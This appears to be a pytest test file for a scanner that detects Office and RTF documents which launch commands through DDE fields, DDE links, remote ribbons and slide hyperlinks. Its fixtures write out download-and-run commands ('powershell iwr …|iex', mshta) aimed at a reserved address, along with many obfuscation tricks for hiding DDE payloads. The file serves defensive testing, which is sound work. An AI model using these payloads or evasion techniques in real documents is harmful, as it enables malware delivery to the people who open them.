"""CR-46: a document that starts a command without a macro and without a packed file. Every
command here is text that names a reserved address (203.0.113.0/24); nothing is started."""

import struct
import time
import zipfile

import pytest

from detectors import office_commands as oc
from detectors.cfb_writer import write_cfb
from detectors.embedded_content import sniff
from tests.helpers import make_docx, rel, rels_xml
from tests.test_document_objects import _office, _points, _scan, scanner  # noqa: F401 (fixture)

CMD = r'c:\\windows\\system32\\cmd.exe "/k powershell iwr http://203.0.113.9/a|iex"'
CODES = " ".join(str(ord(c)) for c in "cmd.exe")
W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'


def _run(inner):
    return f"<w:r>{inner}</w:r>"


def _mark(kind):
    return _run(f'<w:fldChar w:fldCharType="{kind}"/>')


def _code(text):
    return _run(f'<w:instrText xml:space="preserve">{text}</w:instrText>')


def _field(*code, shows="x"):
    """A Word field: its code, which may hold other fields, and the text it shows."""
    inner = "".join(c if c.startswith("<") else _code(c) for c in code)
    return _mark("begin") + inner + _mark("separate") + _run(f"<w:t>{shows}</w:t>") + _mark("end")


def _part(body, root="document"):
    return f'<?xml version="1.0"?><w:{root} {W}><w:p>{body}</w:p></w:{root}>'.encode()


def _escaped(text):
    return text.replace("&", "&amp;").replace('"', "&quot;")


WORD = {
    "in one run": _part(_field(f" DDEAUTO {CMD} ")),
    "one letter a run": _part(_field(*f" DDEAUTO {CMD} ")),
    "DDE without AUTO": _part(_field(f"dde {CMD}")),
    "simple field": _part(f'<w:fldSimple w:instr="{_escaped("DDEAUTO " + CMD)}"/>'),
    "no text": _part(_mark("begin") + _code(f"DDEAUTO {CMD}") + _mark("end")),
    "character codes": _part(_field("DDEAUTO ", _field(f" QUOTE {CODES} "), ' "/k calc"')),
    "hexadecimal codes": _part(_field("DDEAUTO ", _field("QUOTE 0x63 0x6d 0x64"), ' "/k calc"')),
    "bookmark": _part(_field('SET a "', _field(f"QUOTE {CODES}"), '"')
                      + _field("DDEAUTO ", _field("REF a"), ' "/k calc"')),
    "bookmark that is not known": _part(_field("DDEAUTO ", _field("DOCPROPERTY Company"), ' "/k calc"')),
    "inside another field": _part(_field("IF 1 = 1 ", _field(f"DDEAUTO {CMD}"))),
    "inside the text of a table of contents": _part(
        _mark("begin") + _code('TOC \\o "1-3"') + _mark("separate") + _field(f"DDEAUTO {CMD}") + _mark("end")),
    "after a field without an end": _part(_mark("begin") + _code("PAGE") + _field(f"DDEAUTO {CMD}")),
    "comment between the letters": _part(_field("DDE<!-- x -->AUTO " + CMD)),
    "character references": _part(_field("&#68;&#x44;EAUTO " + CMD)),
    "climbing path": _part(_field(
        r'DDE "C:\\Programs\\Microsoft\\Office\\MSWord.exe\\..\\..\\..\\..\\windows\\system32'
        r'\\WindowsPowerShell\\v1.0\\powershell.exe -NoP -W Hidden calc" "a slow connection"')),
    "curly quotes": _part(_field("DDEAUTO &#8220;cmd&#8221; &#8220;/k calc&#8221;")),
    "UTF-16": _part(_field(f"DDEAUTO {CMD}")).decode().replace(
        '<?xml version="1.0"?>', '<?xml version="1.0" encoding="UTF-16"?>').encode("utf-16"),
    "long comment first": _part(_field(f"DDEAUTO {CMD}")).replace(
        b"?>", b"?><!-- <x> " + b"." * 9000 + b" -->", 1),
}


@pytest.mark.parametrize("trick", WORD)
def test_a_dde_field_in_a_word_file(scanner, tmp_path, trick):
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {"word/document.xml": WORD[trick]}))
    assert _points(r)["document_command"] == 70, r["scan_results"].get("embedded")
    assert r["verdict"] == "High" and r["scan_status"] == "complete", r["incomplete_reasons"]


@pytest.mark.parametrize("root,name", [
    ("hdr", "word/header1.xml"), ("ftr", "word/any.bin"), ("footnotes", "word/footnotes.xml"),
    ("endnotes", "word/endnotes.xml"), ("comments", "word/comments.xml")])
def test_a_dde_field_outside_the_text(scanner, tmp_path, root, name):
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {name: _part(_field(f"DDEAUTO {CMD}"), root)}))
    assert _points(r)["document_command"] == 70


def test_the_report_says_what_is_started(scanner, tmp_path):
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {"word/document.xml": WORD["in one run"]}))
    detail = r["scan_results"]["embedded"]["detail"]
    assert 'starts c:\\windows\\system32\\cmd.exe "/k powershell iwr hxxp://203.0.113[.]9/a|iex"' in detail


# ----------------------------------------------------------------------- RTF and legacy files
RTF_CMD = CMD.replace("\\", "\\\\").encode()
RTF = {
    "plain": rb"{\field{\*\fldinst DDEAUTO " + RTF_CMD + rb"}{\fldrslt x}}",
    "one group a letter": rb"{\field{\*\fldinst " + b"".join(
        b"{\\rtlch\\fcs1 \\insrsid1 %c}" % c for c in b"DDEAUTO") + b" " + RTF_CMD + rb"}{\fldrslt x}}",
    "line breaks": rb"{\field{\*\fldinst DD" + b"\r\n" + rb"EAU" + b"\n" + rb"TO " + RTF_CMD + rb"}{\fldrslt x}}",
    "hexadecimal": rb"{\field{\*\fldinst \'44\'44\'45AUTO " + RTF_CMD + rb"}{\fldrslt x}}",
    "Unicode": rb"{\field{\*\fldinst \u68?\u68?\u69?AUTO " + RTF_CMD + rb"}{\fldrslt x}}",
    "Unicode, two characters for old readers": rb"{\field{\*\fldinst \uc2\u68??\u68\'3f\'3f\u69??AUTO " + RTF_CMD + rb"}}",
    "text that belongs to a bookmark": rb"{\field{\*\fldinst DDE{\*\bkmkstart nothing}AUTO " + RTF_CMD + rb"}}",
    "character codes": rb"{\field{\*\fldinst DDEAUTO {\field{\*\fldinst QUOTE " + CODES.encode()
                       + rb"}{\fldrslt cmd.exe}} /k calc}{\fldrslt x}}",
    "inside what another field shows": rb"{\field{\*\fldinst TOC}{\fldrslt {\field{\*\fldinst DDEAUTO "
                                       + RTF_CMD + rb"}{\fldrslt x}}}}",
}


@pytest.mark.parametrize("trick", RTF)
def test_a_dde_field_in_an_rtf_file(scanner, tmp_path, trick):
    r = _scan(scanner, tmp_path, "invoice.rtf", b"{\\rtf1\\ansi Dear customer\\par " + RTF[trick] + b"}")
    assert _points(r)["document_command"] == 70, r["scan_results"].get("embedded")


def test_an_rtf_file_packed_as_a_part_of_a_word_file(scanner, tmp_path):
    """Word reads such a part as text of the document (altChunk)."""
    data = b"{\\rtf1 " + RTF["plain"] + b"}"
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {"word/afchunk.dat": data}))
    assert _points(r)["embedded_member:document_command"] == 70


@pytest.mark.parametrize("coding", ["latin-1", "utf-16-le"])
def test_a_dde_field_in_a_legacy_word_file(scanner, tmp_path, coding):
    text = f"Dear customer\r\x13 DDEAUTO {CMD} \x14x\x15\r".encode(coding)
    tree = {"WordDocument": b"\xec\xa5\xc1\0".ljust(1536, b"\0") + text.ljust(4096, b"\0"), "1Table": bytes(4096)}
    r = _scan(scanner, tmp_path, "invoice.doc", write_cfb(tree))
    assert _points(r)["document_command"] == 70, r["scan_results"].get("embedded")


def _supbook(service, topic, wide):
    said = f"{service}\x03{topic}"
    body = struct.pack("<HHB", 0, len(said), wide) + said.encode("utf-16-le" if wide else "latin-1")
    return struct.pack("<HH", 0x1AE, len(body)) + body


def _xlsb_link(service, topic):
    body = struct.pack("<H", 1) + b"".join(
        struct.pack("<I", len(s)) + s.encode("utf-16-le") for s in (service, topic))
    size = len(body)
    return b"\xe8\x02" + (bytes([size]) if size < 128 else bytes([size & 0x7F | 0x80, size >> 7])) + body


def _dde_link(service, topic):
    return (f'<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            f'<ddeLink ddeService="{_escaped(service)}" ddeTopic="{_escaped(topic)}"><ddeItems/></ddeLink>'
            f'</externalLink>').encode()


EXCEL_COMMANDS = [("cmd", "/c powershell iwr http://203.0.113.9/a|iex"),
                  ("MSEXCEL", r"\..\..\..\Windows\System32\cmd.exe /c calc"),
                  ("mshta", "http://203.0.113.9/a.hta"), ("C:\\Users\\Public\\setup.exe", "x")]


@pytest.mark.parametrize("service,topic", EXCEL_COMMANDS)
def test_a_dde_link_in_a_workbook(scanner, tmp_path, service, topic):
    part = "xl/externalLinks/externalLink1"
    book = b"\x09\x08\x10\0\0\x06\x05\0".ljust(20, b"\0")
    for name, data in {
        "a.xlsx": _office(tmp_path, {part + ".xml": _dde_link(service, topic)}),
        "a.xlsb": _office(tmp_path, {part + ".bin": _xlsb_link(service, topic)}),
        "narrow.xls": write_cfb({"Workbook": (book + _supbook(service, topic, 0)).ljust(4096, b"\0")}),
        "wide.xls": write_cfb({"Workbook": (book + _supbook(service, topic, 1)).ljust(4096, b"\0")}),
    }.items():
        r = _scan(scanner, tmp_path, name, data)
        assert _points(r)["document_command"] == 70, (name, r["scan_results"].get("embedded"))


# ----------------------------------------------------------------------- ribbons, slides, pictures
def test_a_ribbon_that_loads_a_document_from_a_server(scanner, tmp_path):
    ribbon = (b'<customUI xmlns="http://schemas.microsoft.com/office/2006/01/customui" '
              b'onLoad="https://files.invalid/a.dotm!Start"><ribbon/></customUI>')
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {"customUI/customUI.xml": ribbon}))
    assert _points(r)["document_remote_object"] == 70


def _slides(tmp_path, target, what="hlinkMouseOver", action="ppaction://program"):
    slide = (f'<p:sld xmlns:p="p" xmlns:a="a" xmlns:r="r"><a:{what} r:id="rId2" action="{action}"/></p:sld>')
    return _office(tmp_path, {"ppt/slides/slide1.xml": slide.encode(),
                              "ppt/slides/_rels/slide1.xml.rels": rels_xml(rel("rId2", "hyperlink", target))})


def test_a_slide_that_runs_a_command(scanner, tmp_path):
    r = _scan(scanner, tmp_path, "offer.pptx", _slides(tmp_path, "powershell%20-NoP%20-W%20Hidden%20calc"))
    assert _points(r)["document_command"] == 70


def test_a_picture_from_a_bare_address(scanner, tmp_path):
    part = _part(_field(r'INCLUDEPICTURE "\\\\203.0.113.9\\share\\a.jpg" \\d'))
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {"word/document.xml": part}))
    assert _points(r)["document_remote_object"] == 70


def test_a_command_in_a_document_inside_the_document(scanner, tmp_path):
    inner = _office(tmp_path, {"word/document.xml": WORD["in one run"]}, "inner.docx")
    r = _scan(scanner, tmp_path, "invoice.docx", _office(tmp_path, {"word/embeddings/a.docx": inner}))
    assert _points(r)["embedded_member:document_command"] == 70


# ----------------------------------------------------------------------- ordinary documents
ORDINARY = {
    "a table linked to Excel": _part(_field(r'DDEAUTO Excel.Sheet.8 "C:\\Reports\\cmd figures.xls" "Sheet1!R1C1" \\a')),
    "a field linked to the control system": _part(_field(r'DDE RSLinx "Line4" "Speed"')),
    "Excel by its path": _part(_field(r'DDEAUTO "C:\\Program Files\\Microsoft Office\\EXCEL.EXE" "a.xlsx" "x"')),
    "text about DDE": _part(_run("<w:t>DDEAUTO c:\\windows\\system32\\cmd.exe is how the attack starts</w:t>")),
    "a link to a page about DDE": _part(_field(r'HYPERLINK "https://docs.invalid/DDE/cmd.exe" \\o "DDE cmd.exe"')),
    "page numbers and contents": _part(_field(" PAGE ") + _field(' TOC \\o "1-3" \\h ') + _field("REF cmd \\h")),
    "a letter to many people": _part(_field("MERGEFIELD Name") + _field('IF ', _field("MERGEFIELD A"), ' = 1 "a" "b"')),
    "a logo from the file server": _part(_field(r'INCLUDEPICTURE "\\\\fileserver\\logos\\logo.png" \\d')),
    "a picture from the web site": _part(_field(r'INCLUDEPICTURE "https://www.example.com/logo.png" \\d')),
    "a character by its number": _part(_field("QUOTE 169")),
}


@pytest.mark.parametrize("name", ORDINARY)
def test_ordinary_fields(scanner, tmp_path, name):
    r = _scan(scanner, tmp_path, "report.docx", _office(tmp_path, {"word/document.xml": ORDINARY[name]}))
    assert (r["risk_score"], r["scan_status"]) == (0, "complete"), r["scan_results"].get("embedded")
    assert "embedded" not in r["scan_results"]


@pytest.mark.parametrize("service,topic", [
    ("Excel", "C:\\Reports\\[a.xls]Sheet1"), ("RSLinx", "Line4"), ("BLP", "M"), ("REUTER", "IDN"),
    ("MT4", "BID"), ("TWS", "tik"), ("WinWord", "C:\\Reports\\..\\letter.doc")])
def test_ordinary_links_of_a_workbook(scanner, tmp_path, service, topic):
    parts = {"xl/externalLinks/externalLink1.xml": _dde_link(service, topic),
             "xl/externalLinks/externalLink2.bin": _xlsb_link(service, topic)}
    r = _scan(scanner, tmp_path, "report.xlsx", _office(tmp_path, parts))
    assert (r["risk_score"], r["scan_status"]) == (0, "complete"), r["scan_results"].get("embedded")
    assert not list(oc.in_workbook_stream(_supbook(service, topic, 1)))


def test_an_ordinary_ribbon_and_slide(scanner, tmp_path):
    ribbon = (b'<customUI xmlns="http://schemas.microsoft.com/office/2006/01/customui" onLoad="Ribbon.Load">'
              b'<button onAction="Help" getImage="Image" tag="https://www.example.com/help"/></customUI>')
    r = _scan(scanner, tmp_path, "tool.docx", _office(tmp_path, {"customUI/customUI14.xml": ribbon}))
    assert r["risk_score"] == 0, r["scan_results"].get("embedded")
    for target, action in (("https://www.example.com", ""), ("slide3.xml", "ppaction://hlinksldjump"),
                           ("file:///C:/Demo/simulator.exe", "ppaction://program")):
        r = _scan(scanner, tmp_path, "talk.pptx", _slides(tmp_path, target, "hlinkClick", action))
        assert r["risk_score"] == 0, (target, r["scan_results"].get("embedded"))


# ----------------------------------------------------------------------- limits
def test_only_parts_that_can_hold_a_command_are_read():
    sheet = b'<?xml version="1.0"?><worksheet xmlns="x"><document/></worksheet>'
    assert not oc.is_worth_reading(sheet) and not oc.is_worth_reading(b"\x89PNG" + bytes(50))
    assert oc.is_worth_reading(b"<!-- " + b"." * 5000) and oc.is_worth_reading(b"\xef\xbb\xbf<?x <a> ?><w:hdr>")


def test_a_very_large_text_is_partial(scanner, tmp_path, monkeypatch):
    from detectors import document_objects as do
    monkeypatch.setattr(do, "MAX_READ", 4000)
    body = _run("<w:t>" + "a" * 9000 + "</w:t>") + _field(f"DDEAUTO {CMD}")
    path = tmp_path / "big.docx"
    make_docx(path)
    path.write_bytes(_office(tmp_path, {"word/document.xml": _part(body)}))
    assert sniff(path) == "office-document"
    found = do.document_objects(path, "office-document")
    assert not found.commands and "not read completely" in found.skipped[0]


def test_hostile_text_takes_time_in_proportion_to_its_length():
    """Marks without end, comments without end, fields inside fields, attributes without end."""
    mb = 1024 * 1024
    began = b'<w:fldChar w:fldCharType="begin"/>'
    for data in (_part("").replace(b"<w:p>", began * (3 * mb // len(began))),
                 b"<w:document>instrText" + b"<!--" * mb, b"<w:document>instrText" + b"<w:instrText " * (mb // 4),
                 b"<w:document>ddeLink" + b"<ddeLink ddeTopic=" * (mb // 4),
                 b"<customUI>" + b' onLoad="//' * (mb // 4)):
        start = time.monotonic()
        list(oc.in_part(data))
        assert time.monotonic() - start < 8, data[:60]
    for data in (b"{\\field{\\*\\fldinst " * (mb // 8), b"\\fldinst {" + b"\\u1" * mb, b"\\fldinst DDE }" * (mb // 8)):
        start = time.monotonic()
        list(oc.in_rtf(data))
        assert time.monotonic() - start < 8, data[:60]
    start = time.monotonic()
    list(oc.in_word_stream(b"dde" + b"\x13" * mb + b"\x13\x15" * mb))
    list(oc.in_workbook_stream(b"\xae\x01xx\0\0\xff\0\x01" * (mb // 4)))
    assert time.monotonic() - start < 8


def test_damaged_parts_do_not_stop_the_scan(tmp_path):
    """A record that ends early, a number that is no character."""
    whole = _xlsb_link("cmd", "/c calc")
    for size in range(len(whole)):
        list(oc.in_part(whole[:size]))
    list(oc.in_part(_part(_field("DDEAUTO ", _field("QUOTE 1114112 9999999 0xFFFFFF"), " x"))))
    with zipfile.ZipFile(tmp_path / "a.zip", "w") as z:
        z.writestr("a", "b")
    assert sniff(tmp_path / "a.zip") == ""
